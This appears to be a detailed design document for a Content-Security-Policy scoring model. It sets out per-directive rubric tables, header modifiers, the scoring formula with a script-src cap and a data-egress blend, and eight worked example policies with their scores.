One thing this table does not charge for: `'strict-dynamic'` hands the loading decision to every script you trust. Whatever a trusted script loads is trusted as well, from any origin. Against injected markup that is exactly what you want. It is exactly what you do not want when the trusted script is a vendor tag that somebody else can edit, and per Report URI's analysis of the Optimizely incident that is how the second stage got loaded on sites running a nonce plus `'strict-dynamic'`, while a plain host list refused it. I tried charging `'strict-dynamic'` for this and backed it out (Section 13 has what happened). You cannot tell from a header whether the page loads scripts a third party can change, and without knowing that, the same token is the right call on one page and the wrong call on the next. So the scorer sets a `strict_dynamic` flag whenever rule 7 fires and leaves the number alone. If you see the flag and you load vendor scripts, your `connect-src` and `img-src` are the only limit on what those scripts can send out.

**Step 2.** Subtract each of the following deductions that applies, then clamp the total at 0.00.

| Token present in the effective list | Deduction |
|---|---|
| `'unsafe-eval'` | -0.15 |
| `'unsafe-hashes'` | -0.10 |
| `'wasm-unsafe-eval'` | -0.05 |
| `blob:` | -0.10 |

`blob:` gets a deduction rather than the 0.10 scheme-source row that `data:` gets, because the two are not equivalent. Minting a blob URL requires script that is already running, so `blob:` in `script-src` is a gadget amplifier that helps an attacker who already has execution. A `data:` URL can be written straight into injected markup, which makes it an injection primitive. Same family, different severity.

**Step 3.** The Trusted Types modifier comes last. It closes a share of whatever exposure the directive still has:

```
p_script = p + 0.25 * (1 - p)     # require-trusted-types-for 'script'
p_script = p + 0.35 * (1 - p)     # ...and a trusted-types allowlist directive as well
```

So a script directive already sitting at 0.85 goes to 0.8875 with Trusted Types, and one sitting at 0.05 goes to 0.2875. The better your directive already is, the less there is left for Trusted Types to close, which is the behavior I want. This is applied to `p_script` before the cap in Section 8.

Trusted Types was a rubric row worth full credit in 0.1, and that was too generous by a wide margin. It only covers DOM XSS sinks (`innerHTML`, `eval`, and friends). It does nothing about reflected or stored XSS that arrives in the server's response, which is still the bulk of what I find. Closing 25% to 35% of the remaining gap says what it deserves: a real, meaningful control that shuts one category of sink and leaves others open. The exact percentages are judgment, and I am open to argument on them.

### 6.2 Object / Plugin

Rows unchanged from 0.1 in substance; only the category weight moved and the direction flipped.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| `'self'` only (no external origins) | 0.85 |
| External host allowlist | 0.65 |
| `data:` | 0.25 |
| Wildcard `*` or a scheme source | 0.10 |
| Directive absent | 0.00 |

### 6.3 Frame Embedding

Evaluate `frame-ancestors`. No fallback.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| No external origins | 0.92 |
| Exactly 1 external origin (with or without `'self'`) | 0.80 |
| Exactly 2 external origins (with or without `'self'`) | 0.70 |
| 3 or more external origins (with or without `'self'`) | 0.50 |
| `*`, or a scheme source | 0.10 |
| Directive absent | 0.00 |

**Count the external origins; `'self'` is not one of them.** Worth spelling out, because the same shape repeats in Sections 6.4 and 6.7. 0.1 had a row reading "`'self'` (possibly with one trusted origin)" scored at 0.10, sitting *below* the 1-2 entries row in a first-match tree, which made it unreachable for anything but bare `'self'`. The obvious repair is to key the rows on whether `'self'` is present, and that breaks two ways: `frame-ancestors 'self' https://a.example https://b.example` then matches no row at all, and `frame-ancestors https://partner.example` scores *below* `frame-ancestors 'self' https://partner.example`, which allows strictly more. Adding an origin would raise the score.

Counting external origins and ignoring `'self'` avoids both. `'self'` is your own origin; it is never the party that framed you, and whether you also list it changes nothing about who else can. Each additional party you let frame the page does.

### 6.4 Form Actions

Evaluate `form-action`. No fallback. Same shape as frame embedding, because the structure of the risk is the same: every additional origin is another place your credentials can legally be posted.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| No external origins | 0.92 |
| Exactly 1 external origin (with or without `'self'`) | 0.80 |
| Exactly 2 external origins (with or without `'self'`) | 0.70 |
| 3 or more external origins (with or without `'self'`) | 0.50 |
| `*`, or a scheme source | 0.10 |
| Directive absent | 0.00 |

### 6.5 Base URI

Evaluate `base-uri`. No fallback.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| No external origins | 0.92 |
| 1 or more external origins (with or without `'self'`) | 0.60 |
| `*`, or a scheme source | 0.10 |
| Directive absent | 0.00 |

There is almost never a legitimate reason to allow an external origin here, which is why the drop from 0.92 to 0.60 is so steep, and why this table does not bother counting past one. A scheme source belongs with `*` here, because a `<base>` tag pointing anywhere on the HTTPS internet is the whole attack. See the open question about conditional weighting in Section 4.

### 6.6 Style Injection

Evaluate the style chain from rule 5, worse of element and attribute contexts. The same lowest-row rule applies here: `'unsafe-inline'` next to `https:` is scored as the scheme source (0.10), which is the lower of the two.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| Valid nonce or hash, no `'self'`, no host or scheme sources, no active `'unsafe-inline'` | 0.95 |
| `'self'`, no external origins, with or without a valid nonce or hash, no active `'unsafe-inline'` | 0.90 |
| External host allowlist, no active `'unsafe-inline'` | 0.65 |
| Active `'unsafe-inline'` | 0.35 |
| Wildcard `*` or a scheme source | 0.10 |
| Directive absent | 0.00 |

Deduction: `'unsafe-hashes'` subtracts 0.05, clamped at 0.00.

As of 0.3.1, the `'self'` row covers `'self'` with a nonce or hash, for the same reason the script `'self'` row does (Section 6.1). Under 0.3, `style-src 'self' 'nonce-...'` fell into the nonce row at 0.95 and scored above `'self'` alone at 0.90, though it allows strictly more. Every stylesheet on your origin still loads. So does any `<style>` that carries the nonce, and so does any `<link rel=stylesheet>` that carries it, from any host, because the style pre-request check accepts a matching nonce before it looks at the source list (CSP3 §6.1.13.1). The nonce adds a safe path and closes nothing. On the score itself this is worth at most 0.04 points (0.05 x 0.10 x 0.80 x 10), and Example H shows it disappearing in the rounding. It is a fix to the category breakdown and to the tightening goal, not to anyone's rating.

Worth noting, since it trips people up: `style-src 'self' 'unsafe-inline'` is extremely common, because a lot of frameworks inject inline styles and nobody wants to hash them. It scores 0.35, which at a weight of 0.10 costs you 0.65 points against the 1.00 the category could have contributed. That is the model saying this is a real weakness and it is not the one to fix first.

### 6.7 Frame Content

Evaluate `frame-src`, falling back to `child-src` and then `default-src` per rule 5. This category is new in 0.2.

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| No external origins | 0.90 |
| Exactly 1 external origin (with or without `'self'`) | 0.80 |
| Exactly 2 external origins (with or without `'self'`) | 0.70 |
| 3 or more external origins (with or without `'self'`) | 0.50 |
| `data:` | 0.25 |
| Wildcard `*` or a scheme source | 0.10 |
| Directive absent | 0.00 |

The shape follows the frame embedding and form action tables, because the risk grows the same way: every origin you allow is another party whose content can be made to appear inside your page. `data:` gets its own row for the same reason it gets one under `object-src`. An injected `<iframe src="data:text/html,...">` carries its own document in the attribute, so the attacker needs no host, no upload, and nothing on the network that you could have noticed.

`'self'` sits at 0.90 here instead of the 0.92 used for frame embedding and form actions, which is a small deliberate difference: a same-origin iframe is a normal, useful thing that many applications genuinely need, and it is also a place where an open redirect or a user-content page on your own origin becomes a frame you did not intend.

### 6.8 Data Egress

New in 0.3. This category is two source lists, scored separately and then blended.

- The **connect half** is `connect-src`, falling back to `default-src`. It governs `fetch`, XHR, `sendBeacon`, WebSocket and EventSource.
- The **image half** is `img-src`, falling back to `default-src`.

Before scoring either list, drop `data:` and `blob:` from it. Neither one names a place that data can be sent, and `img-src 'self' data:` is a perfectly ordinary thing to need.

Each half is scored against the same table:

| Effective source list | `p` |
|---|---|
| `'none'`, or an empty source list | 1.00 |
| No external origins | 0.92 |
| Exactly 1 external origin (with or without `'self'`) | 0.80 |
| Exactly 2 external origins (with or without `'self'`) | 0.70 |
| 3 or more external origins (with or without `'self'`) | 0.50 |
| `*`, or a scheme source | 0.00 |
| Directive absent | 0.00 |

```
p_egress = 0.70 * p_connect + 0.30 * p_img
```

The shape is the origin-count table from Sections 6.3 and 6.4, for the same reason: every origin you list is another place data can legally go. The one difference is the wildcard row, which is worth 0.00 here and 0.10 everywhere else. Elsewhere the 0.10 is harmless, because a policy that loose is sitting under the script cap anyway. Egress is outside the cap (Section 8), so a 0.10 here would hand a fifth of a point to the checkbox policy in Example C just for having `https:` in its `default-src`, and `connect-src https:` keeps an attacker from sending data to exactly nobody. `wss:` and `ws:` are scheme sources like any other. A WebSocket to anywhere is an exfiltration channel to anywhere.

I split it 70/30 because `connect-src` is the main channel and `img-src` the secondary one. I could have scored `connect-src` alone, and for the incident that prompted this category it would have made no difference to the stolen card data, which went out by `sendBeacon`. That is exactly why I did not. A model that only counts the channel the last attacker happened to pick is a model fitted to one attacker.

I also tried taking the lower of the two halves, on the theory that an attacker uses whichever channel you left open. That gave a both-or-nothing score: fixing `connect-src` on its own left the number unchanged in 47 of the 50 cases I tried, which is a terrible thing to show someone who has just fixed their `connect-src`. With a blend, each fix moves the number when you make it.

One weakness I know about: real `connect-src` lists are long. Of the 84 live policies I scored while testing this, 43 landed in the 3-or-more row, 39 had no effective connect list or a wildcard in it, and exactly two landed anywhere else. So in practice the middle rows of this table do very little, and what it sorts policies into is "absent or wildcard," "a list," and "own origin only." That is still worth knowing. Finer rows are a candidate for 0.4, once I can set the thresholds from the csp-lab dataset instead of guessing at them.

---

## 7. Other Headers as Modifiers

A couple of response headers overlap with CSP directives. A modifier assigns a protection value to one specific category, and since the gate below means the category is sitting at 0.00 whenever a modifier can apply, an assignment is all that is needed. (0.1 gave two conflicting definitions for this, a cap on maximum contribution in prose and a proportional reduction in the formula. Both are gone.)

| Header | Value | Category | Sets `p` to |
|---|---|---|---|
| `X-Frame-Options` | `DENY` | Frame Embedding | 0.80 |
| `X-Frame-Options` | `SAMEORIGIN` | Frame Embedding | 0.60 |

### X-Frame-Options

**The gate condition is the important part.** `X-Frame-Options` is applied **only when no enforced policy contains a `frame-ancestors` directive at all.** In 0.1 the gate keyed off the category's own score instead, which is a different condition. That older gate would have credited a site running `frame-ancestors *` plus `X-Frame-Options: DENY`, and browsers ignore `X-Frame-Options` entirely when `frame-ancestors` is present (CSP3 §6.4.2.2), so the site's actual behavior is wide-open framing. The old rule would have rewarded it. If `frame-ancestors` is present in an enforced policy, in any form, the modifier does not apply.

**The values are a judgment call, and a big change.** 0.1 allowed `DENY` to recover only 40% of what the missing directive cost, and justified that partly with "policies that rely solely on `X-Frame-Options` represent an outdated configuration." That is a statement about how current the configuration is, and this score is supposed to measure protection. For the actual attack, clickjacking, `X-Frame-Options: DENY` is functionally equivalent to `frame-ancestors 'none'` in every browser a real user is running. So the credit should be large, and 0.2 gives it 0.80 of the 1.00 that `frame-ancestors 'none'` would earn.

The 0.20 I am holding back is for deployment fragility: `X-Frame-Options` cannot be delivered by `<meta>` (so a page relying on it loses it in any context where headers are stripped or rewritten), and `SAMEORIGIN` ancestor-chain checking varied historically between browsers, with some checking only the top-level document rather than every ancestor. `SAMEORIGIN` gets 0.60 for that reason. I want to flag clearly that 0.80 and 0.60 are my judgment and someone will reasonably argue for 0.90 and 0.70, or for 0.60 and 0.40.

### What happened to the Permissions-Policy modifier

It is deleted. In 0.1, `Permissions-Policy` applied a 5% reduction to Style Injection, and I cannot reconstruct a defensible reason for that pairing: `Permissions-Policy` governs access to browser APIs like camera and geolocation, and has nothing to do with CSS injection. Even taking the pairing at face value, the maximum possible effect was 0.05 x 0.10 x 9 under 0.1's scale, which is 0.045 points, comfortably below the one-decimal reporting precision. It could never change a displayed score. Presence is now reported as a flag and nothing more.

### Why not more headers

`X-Content-Type-Options: nosniff`, `Strict-Transport-Security`, and `Referrer-Policy` are all worth having and none of them change the answer to "how much client-side attack surface does this policy leave open." Folding them in would dilute the CSP-specific signal and turn this into a worse version of a general header grader, which already exists and which you should also run.

---

## 8. How the Number Gets Made

**Step 1.** Resolve the effective source lists per Section 5: one for each of the seven injection categories, plus the two halves of Data Egress.

**Step 2.** Apply the rubrics from Section 6 to get protection values `p_i` in [0.00, 1.00].

**Step 3.** Apply the Trusted Types modifier to `p_script`, and the `X-Frame-Options` modifier to `p_frame` if its gate condition is met.

```
p_script = max(base - deductions, 0.00)
p_script = p_script + tt_share * (1 - p_script)    # tt_share is 0.25 or 0.35
p_frame  = xfo_value                                # only if no enforced frame-ancestors
```

**Step 4.** Compute the weighted sum.

```
weighted = SUM( w_i * p_i )     for the seven injection categories, SUM(w_i) = 1.00
```

**Step 5.** Apply the script cap.

```
injection = min(weighted, p_script)
```

**Step 6.** Blend in egress and scale.

```
p_egress  = 0.70 * p_connect + 0.30 * p_img
csp_score = 10.0 * (0.80 * injection + 0.20 * p_egress)
```

**Step 7.** Round to one decimal place. The result runs from 0.0 to 10.0.

Steps 1 through 5 are the whole of the 0.2 formula, untouched. What 0.2 called the score is now `injection`, and it is worth four fifths of the result.

### The cap, in plain English

The injection part of your score can never be higher than your `script-src`. That is the whole rule, and it was the most important change in 0.2. Section 4 of 0.1 said, correctly, that open script execution makes every other directive academic, and then the formula went ahead and averaged it away: a policy with no `script-src` at all but perfect values everywhere else came out in the comfortable middle of 0.1's range and got a reassuring label. A site where an attacker can run arbitrary JavaScript in your users' sessions has not earned a middling result. Under the cap that policy has an injection value of **0.00**, because that is what its script directive is worth and none of the other six can lift it.

Two consequences worth stating out loud. Once the cap is what binds, improvements to the other six injection categories stop moving the number, which is intentional: if your script directive is absent, tightening `base-uri` is not the work. When the weighted sum is the lower of the two, it does the talking and all seven categories matter normally. Example B in the next section is a policy that has fixed its script problem completely and still lands in the Weak band, which is exactly the behavior I wanted.

### Why egress sits outside the cap

The cap comes from one argument: if an attacker can run script in your origin, your `form-action` and your `base-uri` are decorative, so they should not be able to prop the number up. Egress is the one category where that argument runs backwards. It does nothing at all *until* script is running, and at that point it is most of what you have left. Under the cap, I would be switching it off in exactly the cases it exists for.

I did try it under the cap first, as an eighth weighted category, because that was the smaller change. Fixing `connect-src` moved the score in 7 of the 50 cases I tried. In the other 43 the script value was low enough that the cap swallowed the improvement.

So egress is added after the cap, and three things follow that are worth stating out loud. A policy with a wide-open `script-src` and a tight `connect-src` no longer scores 0.0 (Example F is one, and it gets 1.8). No policy reaches the Strong band without an egress limit, because with `p_egress` at 0.00 the ceiling is 8.0. And "your score can never be higher than your `script-src`," which was the headline of 0.2, is now true of four fifths of the score.

### Bands

| Score | Rating | What it means |
|---|---|---|
| 8.5 - 10.0 | Strong | Restrictive policy; little left to tighten. |
| 6.5 - 8.4 | Moderate | Real protection with a gap or two worth closing. |
| 4.0 - 6.4 | Weak | Several attack surfaces left open. |
| 1.5 - 3.9 | Poor | Little practical protection; probably a checkbox policy. |
| 0.0 - 1.4 | Negligible | No CSP, or one that may as well not be there. |

### Output contract

JSON output carries `csp_score`, always carries `rating` even when a caller only asked for the number, and always carries `model_version`. Higher is better, on a 0.0 to 10.0 scale, and 0.0 covers both "no CSP" and "a policy that stops nothing." How a tool chooses to show the difference between those two (a dash, the word "none", a separate flag) is the tool's business and outside this calculator.

`model_version` is not bookkeeping: the scores in this document will change between versions, so a CI gate written as `--min-score 7.5` has to be pinned to a model version or your build breaks on an upgrade for reasons that have nothing to do with your code. The CLI requires the pin.

---

## 9. Worked Examples

All eight are computed by hand below. A through D are the 0.2 examples, rescored. E and F are new in 0.3, and G and H are new in 0.3.1. The 0.3.1 changes leave A through F exactly where 0.3.0 put them. If you get a different number, that is a bug in this document and I would like to hear about it.

### Example A: a full nonce-based policy

```
Content-Security-Policy:
  script-src 'nonce-VOSYT20SImp81YScafJexg==' 'strict-dynamic';
  object-src 'none';
  style-src 'self';
  frame-src 'self';
  frame-ancestors 'self';
  form-action 'self';
  base-uri 'none'
```

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Script Execution | nonce + `'strict-dynamic'` | strict-dynamic with valid nonce | 0.90 | 0.40 | 0.360 |
| Object / Plugin | `'none'` | `'none'` | 1.00 | 0.05 | 0.050 |
| Frame Embedding | `'self'` | `'self'` only | 0.92 | 0.15 | 0.138 |
| Form Actions | `'self'` | `'self'` only | 0.92 | 0.15 | 0.138 |
| Base URI | `'none'` | `'none'` | 1.00 | 0.10 | 0.100 |
| Style Injection | `'self'` | `'self'` only | 0.90 | 0.10 | 0.090 |
| Frame Content | `'self'` | `'self'` only | 0.90 | 0.05 | 0.045 |
| **weighted** | | | | | **0.921** |

```
injection = min(0.921, 0.90) = 0.90
p_egress  = 0.70 * 0.00 + 0.30 * 0.00 = 0.00      # no connect-src, no img-src, no default-src
csp_score = 10.0 * (0.80 * 0.90 + 0.20 * 0.00)
          = 10.0 * 0.72
          = 7.2
```

**7.2 / 10.0 (Moderate).** This policy scored 9.0 under 0.2, and nothing about it has changed except what I count. Note which number won the `min()`: the weighted sum is 0.921, but the script value of 0.90 is lower, so the cap binds and the script directive sets the injection value single-handedly. That part reads the same as it did before. Everything else in the injection group is better than the script directive, so the script directive is the answer.

Then egress adds nothing, because there is no `connect-src`, no `img-src`, and no `default-src` for either one to inherit. Code running in this page can send data anywhere it likes. Whether that is worth 1.8 points is the biggest judgment call in 0.3 (Section 13). The scorer also sets the `strict_dynamic` flag on this policy.

The nonce here is a real 128-bit value, which matters under rule 8: swap in `'nonce-abc123'` and rule 8 gives the nonce no credit, so the script value drops from 0.90 to the 0.65 row in Section 6.1.

### Example B: Google's recommended backward-compatible strict CSP

```
Content-Security-Policy:
  script-src 'nonce-AAPYI1KqZa5DErkp38/t6A==' 'strict-dynamic' 'unsafe-inline' https: http:;
  object-src 'none';
  base-uri 'none'
```

Rule 7 fires first: `'strict-dynamic'` plus a valid nonce discards `'unsafe-inline'`, `https:` and `http:` before scoring, leaving `'nonce-...' 'strict-dynamic'`.

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Script Execution | nonce + `'strict-dynamic'` (rest discarded) | strict-dynamic with valid nonce | 0.90 | 0.40 | 0.360 |
| Object / Plugin | `'none'` | `'none'` | 1.00 | 0.05 | 0.050 |
| Frame Embedding | absent | absent | 0.00 | 0.15 | 0.000 |
| Form Actions | absent | absent | 0.00 | 0.15 | 0.000 |
| Base URI | `'none'` | `'none'` | 1.00 | 0.10 | 0.100 |
| Style Injection | absent | absent | 0.00 | 0.10 | 0.000 |
| Frame Content | absent (no `default-src` to inherit) | absent | 0.00 | 0.05 | 0.000 |
| **weighted** | | | | | **0.510** |

```
injection = min(0.510, 0.90) = 0.510
p_egress  = 0.70 * 0.00 + 0.30 * 0.00 = 0.00
csp_score = 10.0 * (0.80 * 0.510 + 0.20 * 0.00)
          = 10.0 * 0.408
          = 4.1
```

**4.1 / 10.0 (Weak).** This is the example I would point at first. The policy is the spec's own recommended recipe for strict CSP with backward compatibility, and it has genuinely solved the script problem: 0.90, the same value as Example A, because rule 7 correctly throws away the compatibility tokens. Version 0.1 scored this exact policy one rung above "no policy at all" on script, which was flatly wrong.

But solving XSS is not the whole job, and this policy does nothing else. No `frame-ancestors`, so it can be framed. No `form-action`, so a markup injection can repoint the login form. No `style-src`, so CSS injection is unconstrained. No `frame-src` and no `default-src` for it to inherit, so an injected iframe can pull in anything it likes. Four categories sitting at 0.00, and nothing for egress either, is what holds a policy with an excellent script directive down in the Weak band, and I think that is the right answer: the strict-CSP recipe is the hard part, it is done, and there are four one-line directives left to add that would turn this into Example A (7.2), plus a `connect-src` and an `img-src` that would turn it into Example E (8.9).

### Example C: the checkbox policy

```
Content-Security-Policy: default-src 'self' 'unsafe-inline' 'unsafe-eval' https:
```

Every category with a fallback resolves through `default-src`. There is no nonce, so `'unsafe-inline'` is active. For script, both the scheme-source row (0.10) and the active-`'unsafe-inline'` row (0.05) describe the list, so the lower one wins, then `'unsafe-eval'` takes off 0.15 and the total clamps at 0.00. Style works the same way: `'unsafe-inline'` is 0.35 and the `https:` scheme source is 0.10, so 0.10.

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Script Execution | via `default-src` | active `'unsafe-inline'` 0.05, `-0.15` eval, clamped | 0.00 | 0.40 | 0.000 |
| Object / Plugin | via `default-src` | scheme source `https:` | 0.10 | 0.05 | 0.005 |
| Frame Embedding | absent (no fallback) | absent | 0.00 | 0.15 | 0.000 |
| Form Actions | absent (no fallback) | absent | 0.00 | 0.15 | 0.000 |
| Base URI | absent (no fallback) | absent | 0.00 | 0.10 | 0.000 |
| Style Injection | via `default-src` | scheme source `https:` | 0.10 | 0.10 | 0.010 |
| Frame Content | via `default-src` | scheme source `https:` | 0.10 | 0.05 | 0.005 |
| **weighted** | | | | | **0.020** |

```
injection = min(0.020, 0.00) = 0.00
p_egress  = 0.70 * 0.00 + 0.30 * 0.00 = 0.00      # both halves inherit https: from default-src
csp_score = 10.0 * (0.80 * 0.00 + 0.20 * 0.00)
          = 0.0
```

**0.0 / 10.0 (Negligible).** This is the policy from the top of the document, and it is the one I find most often in the wild. It ties with having no CSP header whatsoever, which is the honest answer: with `'unsafe-inline'` and `'unsafe-eval'` active and `https:` as a source, there is no injected script this policy stops. Someone will object that surely a present-but-useless policy should rank slightly above nothing at all, on the theory that partial credit encourages progress. I do not agree. There is no attack it prevents, so there is no credit to give, and a scoring system that awards points for a header that does nothing is how we got the pass/fail scanners in the first place.

This is the policy the 0.00 wildcard row in Section 6.8 is there for. With the 0.10 the other tables use, the `https:` in this `default-src` would have earned it a 0.2.

### Example D: no CSP, with X-Frame-Options

```
(no Content-Security-Policy header)
X-Frame-Options: DENY
```

No enforced policy means no `frame-ancestors` anywhere, so the modifier gate in Section 7 opens and Frame Embedding is set to 0.80.

| Category | Effective value | Rubric row | p_i (raw) | Modifier | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|---|---|
| Script Execution | absent | absent | 0.00 | none | 0.00 | 0.40 | 0.000 |
| Object / Plugin | absent | absent | 0.00 | none | 0.00 | 0.05 | 0.000 |
| Frame Embedding | absent | absent | 0.00 | XFO DENY, set to 0.80 | 0.80 | 0.15 | 0.120 |
| Form Actions | absent | absent | 0.00 | none | 0.00 | 0.15 | 0.000 |
| Base URI | absent | absent | 0.00 | none | 0.00 | 0.10 | 0.000 |
| Style Injection | absent | absent | 0.00 | none | 0.00 | 0.10 | 0.000 |
| Frame Content | absent | absent | 0.00 | none | 0.00 | 0.05 | 0.000 |
| **weighted** | | | | | | | **0.120** |

```
injection = min(0.120, 0.00) = 0.00
p_egress  = 0.00                                   # no policy, so both halves are absent
csp_score = 10.0 * (0.80 * 0.00 + 0.20 * 0.00)
          = 0.0
```

**0.0 / 10.0 (Negligible).** The `X-Frame-Options` header does real work here and you can see it doing that work: Frame Embedding shows 0.80 instead of 0.00 in the category breakdown, the modifier is listed in the output, and the weighted sum comes to 0.120 instead of 0.000. And the score does not move, because the script cap is sitting at 0.00 and no amount of clickjacking protection changes the fact that there is no CSP. This is the cap behaving correctly, and the credit for the header shows up in the breakdown, which is where it belongs.

### Example E: Example A, with egress limits

```
Content-Security-Policy:
  script-src 'nonce-VOSYT20SImp81YScafJexg==' 'strict-dynamic';
  object-src 'none';
  style-src 'self';
  frame-src 'self';
  frame-ancestors 'self';
  form-action 'self';
  base-uri 'none';
  connect-src 'self' https://api.example.com;
  img-src 'self' data:
```

The seven injection categories are exactly Example A's, so `weighted` is 0.921 and `injection` is 0.90 again. The two new lines only touch egress:

| Half | Effective value | Rubric row | p |
|---|---|---|---|
| connect | `'self'` plus one host | exactly 1 external origin | 0.80 |
| image | `'self'` (`data:` dropped) | no external origins | 0.92 |

```
p_egress  = 0.70 * 0.80 + 0.30 * 0.92 = 0.836
csp_score = 10.0 * (0.80 * 0.90 + 0.20 * 0.836)
          = 10.0 * 0.8872
          = 8.9
```

**8.9 / 10.0 (Strong).** Two lines of policy took Example A from 7.2 to 8.9. The `strict_dynamic` flag is still set, and it should be: if this page loads a script that somebody else can change, that script can still pull in a second stage from anywhere. What it can no longer do is `fetch`, beacon or image-request what it collects to any host except this origin and `api.example.com`. For a page with vendor scripts on it, that is the difference between Example A and this one.

### Example F: egress limits and nothing else

```
Content-Security-Policy:
  script-src 'self' 'unsafe-inline' 'unsafe-eval' https:;
  connect-src 'self';
  img-src 'self'
```

There is no `default-src`, so nothing is inherited. The script list scores the way Example C's did: active `'unsafe-inline'` is the lower row at 0.05, `'unsafe-eval'` takes off 0.15, and the total clamps at 0.00.

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Script Execution | as written | active `'unsafe-inline'` 0.05, `-0.15` eval, clamped | 0.00 | 0.40 | 0.000 |
| Object / Plugin | absent | absent | 0.00 | 0.05 | 0.000 |
| Frame Embedding | absent | absent | 0.00 | 0.15 | 0.000 |
| Form Actions | absent | absent | 0.00 | 0.15 | 0.000 |
| Base URI | absent | absent | 0.00 | 0.10 | 0.000 |
| Style Injection | absent | absent | 0.00 | 0.10 | 0.000 |
| Frame Content | absent | absent | 0.00 | 0.05 | 0.000 |
| **weighted** | | | | | **0.000** |

| Half | Effective value | Rubric row | p |
|---|---|---|---|
| connect | `'self'` | no external origins | 0.92 |
| image | `'self'` | no external origins | 0.92 |

```
injection = min(0.000, 0.00) = 0.00
p_egress  = 0.70 * 0.92 + 0.30 * 0.92 = 0.92
csp_score = 10.0 * (0.80 * 0.00 + 0.20 * 0.92)
          = 10.0 * 0.184
          = 1.8
```

**1.8 / 10.0 (Poor).** I expect this one to draw fire, because it looks like it contradicts what I said under Example C about giving no credit to a policy that stops nothing. The difference is that this policy stops something. Any XSS in the application fires under it and the injected script can read whatever it likes. Then it cannot `fetch`, beacon or image-request what it read to a host of the attacker's choosing. That is where 17 organizations found themselves during the Optimizely incident: the payload ran, and the data theft failed. Under 0.2 a policy like this one scored 0.0, the same as no CSP at all, and I do not think that is defensible.

"Poor" is about right, though. The attacker still has script in the page, and a determined one has other ways out, starting with sending the user somewhere with the data in the URL.

### Example G: the backward-compatible recipe, with the nonce missing

```
Content-Security-Policy:
  script-src 'strict-dynamic' 'unsafe-inline' https: http:;
  object-src 'none';
  base-uri 'none'
```

This is Example B without its nonce, which is what a page sends when the template step that fills in the nonce did not run. Rule 7 fires anyway and discards `'unsafe-inline'`, `https:` and `http:`. That leaves `'strict-dynamic'` with no nonce or hash, the 0.95 row.

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Script Execution | `'strict-dynamic'` (the rest discarded) | `'strict-dynamic'` with no nonce or hash | 0.95 | 0.40 | 0.380 |
| Object / Plugin | `'none'` | `'none'` | 1.00 | 0.05 | 0.050 |
| Frame Embedding | absent | absent | 0.00 | 0.15 | 0.000 |
| Form Actions | absent | absent | 0.00 | 0.15 | 0.000 |
| Base URI | `'none'` | `'none'` | 1.00 | 0.10 | 0.100 |
| Style Injection | absent | absent | 0.00 | 0.10 | 0.000 |
| Frame Content | absent (no `default-src` to inherit) | absent | 0.00 | 0.05 | 0.000 |
| **weighted** | | | | | **0.530** |

```
injection = min(0.530, 0.95) = 0.530
p_egress  = 0.00
csp_score = 10.0 * (0.80 * 0.530 + 0.20 * 0.00)
          = 10.0 * 0.424
          = 4.2
```

**4.2 / 10.0 (Weak).** Under 0.3.0 this policy scored 0.4. Rule 7 needed a nonce before it would fire, so the scorer read the `https:` and `'unsafe-inline'` that browsers had already discarded, took the 0.05 row, and the cap held the whole injection group to 0.05. Load it in a browser and nothing runs: not an inline script, not an event handler, not a file from your own origin, not one from an allowed host (Section 13 has the repro). It is above Example B's 4.1 because it allows strictly less than Example B, which is the tightening goal doing its job.

This page is almost certainly broken, and the `strict_dynamic_no_nonce` flag is there to say so. The number says what the policy protects, which against injected markup is everything.

Two near neighbours, because they are how this usually looks in the wild. If the template left an empty `'nonce-'` behind, the policy scores exactly this, 4.2: browsers do not treat that token as a nonce, and rule 8 drops it. If the nonce is there but too short (`'nonce-abc123'`), the browser runs whatever carries it. Rule 10 then keeps the `'unsafe-inline'` in this list active, and the policy stays at 0.4, its 0.3.0 score. That is deliberately pessimistic and frozen until 0.4 (rule 10). Without the `'unsafe-inline'`, it would be the 0.65 row and score 3.3.

### Example H: Example B, plus a `style-src` with a nonce

```
Content-Security-Policy:
  script-src 'nonce-AAPYI1KqZa5DErkp38/t6A==' 'strict-dynamic' 'unsafe-inline' https: http:;
  object-src 'none';
  base-uri 'none';
  style-src 'self' 'nonce-AAPYI1KqZa5DErkp38/t6A=='
```

Everything but the last line is Example B, so the other six injection categories are Example B's and add up to 0.510. The style list is `'self'` and a nonce, which is the `'self'` row.

| Category | Effective value | Rubric row | p_i | w_i | w_i x p_i |
|---|---|---|---|---|---|
| Style Injection | `'self'` plus a valid nonce | `'self'`, with or without a nonce or hash | 0.90 | 0.10 | 0.090 |
| **weighted** (with Example B's other six) | | | | | **0.600** |

```
injection = min(0.600, 0.90) = 0.600
p_egress  = 0.00
csp_score = 10.0 * (0.80 * 0.600 + 0.20 * 0.00)
          = 10.0 * 0.480
          = 4.8
```

**4.8 / 10.0 (Weak).** Under 0.3.0 the style row was the nonce row at 0.95, and the score was 4.84. The same policy with plain `style-src 'self'` scored 4.80, so adding the nonce raised the score while letting more stylesheets in. Now the two policies are equal at 4.80, and both round to 4.8 in either version. That is what this fix is: the category breakdown stops claiming the nonce made style safer, and the displayed score almost never notices.

---

## 10. Leftover Edge Cases

Most of what was in this section in 0.1 became actual resolution rules in Section 5, which is where it belonged. What is left:

**No headers at all.** Every category is absent, every raw value is 0.00, and the score is 0.0. With a modifier header present the weighted sum rises a little, but the script cap keeps the score pinned at 0.0, as in Example D.

**Malformed or unparseable policies.** A directive name the parser does not recognize is ignored (CSP3 requires browsers to ignore unknown directives, so the scorer does too) and reported in a flag. A policy that is entirely unparseable is scored as absent, with a flag, on the grounds that a browser will not get anything useful out of it either.

